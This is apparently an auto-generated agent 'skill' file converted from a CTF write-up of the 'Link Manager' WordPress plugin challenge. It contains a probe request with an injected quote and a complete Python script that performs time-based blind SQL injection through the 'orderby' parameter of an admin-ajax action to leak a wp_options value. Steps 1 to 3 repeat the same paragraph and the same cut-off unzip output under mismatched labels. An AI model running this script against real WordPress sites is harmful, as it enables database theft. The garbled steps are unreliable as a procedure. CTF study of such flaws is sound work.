---
id: challenge-link-manager-596c12
name: Link Manager
description: 35 solves / 100 points Overall difficulty for me (From 1-10 stars): ★★★☆☆☆☆☆☆☆
category: web
triggers: [link manager, sql_injection, unknown, link, manager]
tools: [python, file, git, docker]
artifacts: [.yml]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-8c22cdb36039
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Link Manager

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-8c22cdb36039.json` (`TECH-A970F378E9F3C814`)
**Source validation:** `imported`

## When to use

- Link Manager
- sql_injection
- Unknown

## Steps

### 1. Enumeration

Index page: Nothing interested, it's just the default WordPress theme. In this challenge, we can download a file: After unzipping the zip file, we're given with the setup of the WordPress environment and a plugin called link-manager. First off, what's our objective in this challenge? Where's the flag? In file server-given/.env, we can see that the flag is defined in here: This file is ultimately included in the MySQL database service's environment variable: server-given/docker-compose.yml: Hmm..

```bash
FLAG_NAME="flag_links_data"
FLAG_VALUE="REDACTED"
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/Patchstack-WCUS-Capture-The-Flag/Link-Manager)-[2024.09.21|17:09:53(HKT)] └> file attachment.zip attachment.zip: Zip archive data, at least v1.0 to extract, compression method=store ┌[siunam♥Mercury]-(~/ctf/Patchstack-WCUS-Capture-The-Flag/Link-Manager)-[2024.09.21|17:09:54(HKT)] └> unzip attachment.zip Archive: attachment.zip creating: server-given/ inflating: server-given/deploy.sh inflating: server-given/Makefile creating: server-given/challenge-custom/ creating: serv

### 2. Enumeration (command 2)

Index page: Nothing interested, it's just the default WordPress theme. In this challenge, we can download a file: After unzipping the zip file, we're given with the setup of the WordPress environment and a plugin called link-manager. First off, what's our objective in this challenge? Where's the flag? In file server-given/.env, we can see that the flag is defined in here: This file is ultimately included in the MySQL database service's environment variable: server-given/docker-compose.yml: Hmm.. Documented artifact: POST /wp-admin/admin-ajax.php HTTP/1.1 Host: localhost Content-Type: application/x-www-form-urlencoded Content-Length: 64 action=get_link_data&link_name=test'&order=asc&orderby=link_name

**Expected:** ┌[siunam♥Mercury]-(~/ctf/Patchstack-WCUS-Capture-The-Flag/Link-Manager)-[2024.09.21|17:09:53(HKT)] └> file attachment.zip attachment.zip: Zip archive data, at least v1.0 to extract, compression method=store ┌[siunam♥Mercury]-(~/ctf/Patchstack-WCUS-Capture-The-Flag/Link-Manager)-[2024.09.21|17:09:54(HKT)] └> unzip attachment.zip Archive: attachment.zip creating: server-given/ inflating: server-given/deploy.sh inflating: server-given/Makefile creating: server-given/challenge-custom/ creating: serv

### 3. Enumeration (command 3)

Index page: Nothing interested, it's just the default WordPress theme. In this challenge, we can download a file: After unzipping the zip file, we're given with the setup of the WordPress environment and a plugin called link-manager. First off, what's our objective in this challenge? Where's the flag? In file server-given/.env, we can see that the flag is defined in here: This file is ultimately included in the MySQL database service's environment variable: server-given/docker-compose.yml: Hmm.. Documented artifact: POST /wp-admin/admin-ajax.php HTTP/1.1 Host: localhost Content-Type: application/x-www-form-urlencoded Content-Length: 64 action=get_link_data&link_name=test\&order=asc&orderby=link_name

**Expected:** ┌[siunam♥Mercury]-(~/ctf/Patchstack-WCUS-Capture-The-Flag/Link-Manager)-[2024.09.21|17:09:53(HKT)] └> file attachment.zip attachment.zip: Zip archive data, at least v1.0 to extract, compression method=store ┌[siunam♥Mercury]-(~/ctf/Patchstack-WCUS-Capture-The-Flag/Link-Manager)-[2024.09.21|17:09:54(HKT)] └> unzip attachment.zip Archive: attachment.zip creating: server-given/ inflating: server-given/deploy.sh inflating: server-given/Makefile creating: server-given/challenge-custom/ creating: serv

### 4. Exploitation

Armed with the above information, we can write a solve script to exfiltrate the flag option's value! solve.py Flag: <REDACTED_FLAG>

```python
#!/usr/bin/env python3
import requests
import re
import random
from bs4 import BeautifulSoup
from binascii import hexlify
from string import ascii_letters, digits
from time import time

class Solver:
    def __init__(self, baseUrl):
        self.baseUrl = baseUrl
        self.session = requests.session()
        self.AJAX_NONCE_REGEX_PATTERN = re.compile('\'(.*)\'')
        self.AJAX_ENDPOINT = f'{self.baseUrl}/wp-admin/admin-ajax.php'
        self.AJAX_ACTION_SUBMIT_LINK = 'submit_link'
        self.AJAX_ACTION_GET_LINK_DATA = 'get_link_data'
        self.RANDOM_LINK_NAME = ''.join(random.choice(ascii_letters) for i in range(10))
        self.CHARACTER_SET = ascii_letters + digits + '{}_'
        self.COLUMN_NAME = 'option_value'
        self.TABLE_NAME = 'wp_options'
        self.FLAG_OPTION_NAME = hexlify(b'flag_links_data').decode()
        self.DELAY_TIME = 1

    def getNonce(self):
        print('[*] Getting a valid AJAX nonce...')
        soup = BeautifulSoup(self.session.get(self.baseUrl).text, 'html.parser')

        ajaxNonceVariable = soup.findAll('script')[6].text.strip()
        ajaxNonce = re.search(self.AJAX_NONCE_REGEX_PATTERN, ajaxNonceVariable).group(1)
        print(f'[+] Valid AJAX nonce: {ajaxNonce}')
        return ajaxNonce

    def createSubmitLink(self, nonce):
        print('[*] Creating a new submit link...')
        data = {
            'action': self.AJAX_ACTION_SUBMIT_LINK,
            'nonce': nonce,
            'url': 'http://example.com/',
            'name': self.RANDOM_LINK_NAME,
            'description': 'foobar'
        }
        responseStatusCode = self.session.post(self.AJAX_ENDPOINT, data=data).status_code
        if responseStatusCode != 200:
            print('[-] Unable to create a new submit link')
            exit(0)

        print(f'[+] Created a new submit link with name "{self.RANDOM_LINK_NAME}"')

    def leakFlag(self):
        print(f'[*] Leaking the flag option via blind SQL injection in AJAX action "{self.AJAX_ACTION_GET_LINK_DATA}"...')
        position = 1
        leakedCharacters = ''

        while True:
            for character in self.CHARACTER_SET:
                print(f'[*] Current leaking character: {character} at position {position}', end='\r')

                hexedCharacter = hexlify(character.encode()).decode()
                payload = f'(SELECT IF(MID( (SELECT option_value FROM wp_options WHERE option_name = <REDACTED_FLAG>) ,{position},1)=<REDACTED_FLAG>,SLEEP({self.DELAY_TIME}),NULL))'
                data = {
                    'action': self.AJAX_ACTION_GET_LINK_DATA,
                    'link_name': self.RANDOM_LINK_NAME,
                    'order': 'asc',
                    'orderby': payload
                }

                startTime = time()
                self.session.post(self.AJAX_ENDPOINT, data=data)
                endTime = time() - startTime

                if character == self.CHARACTER_SET[-1] and endTime <= 1:
                    print('\n[-] Looped through all the possible characters')
                    if len(leakedCharacters) != 0:
                        print(f'[+] Leaked characters: {leakedCharacters}')

                    exit(0)
                if endTime <= self.DELAY_TIME:
                    continue

                print(f'\n[+] Correct character {character} at position {position} | End time: {endTime}')
                position += 1
                leakedCharacters += character
                break

    def solve(self):
        ajaxNonce = self.getNonce()
        self.createSubmitLink(ajaxNonce)

        self.leakFlag()

if __name__ == '__main__':
    # baseUrl = 'http://localhost' # for local testing
    baseUrl = 'http://{target_ip}:9097'
    solver = Solver(baseUrl)

    solver.solve()
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/Patchstack-WCUS-Capture-The-Flag/Link-Manager)-[2024.09.21|20:00:45(HKT)] └> python3 solve.py [*] Getting a valid AJAX nonce... [+] Valid AJAX nonce: 1021da9893 [*] Creating a new submit link... [+] Created a new submit link with name "bgbycaGVoe" [*] Leaking the flag option via blind SQL injection in AJAX action "get_link_data"... [*] Current leaking character: c at position 1 [+] Correct character c at position 1 | End time: 1.4865663051605225 [*] Current leaking chara

## Placeholders to review

`FLAG_NAME`, `FLAG_VALUE`, `REDACTED`, `AJAX_NONCE_REGEX_PATTERN`, `AJAX_ENDPOINT`, `AJAX_ACTION_SUBMIT_LINK`, `AJAX_ACTION_GET_LINK_DATA`, `RANDOM_LINK_NAME`, `CHARACTER_SET`, `COLUMN_NAME`, `TABLE_NAME`, `FLAG_OPTION_NAME`, `DELAY_TIME`, `AJAX`, `SELECT`, `MID`, `FROM`, `WHERE`, `REDACTED_FLAG`, `SLEEP`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
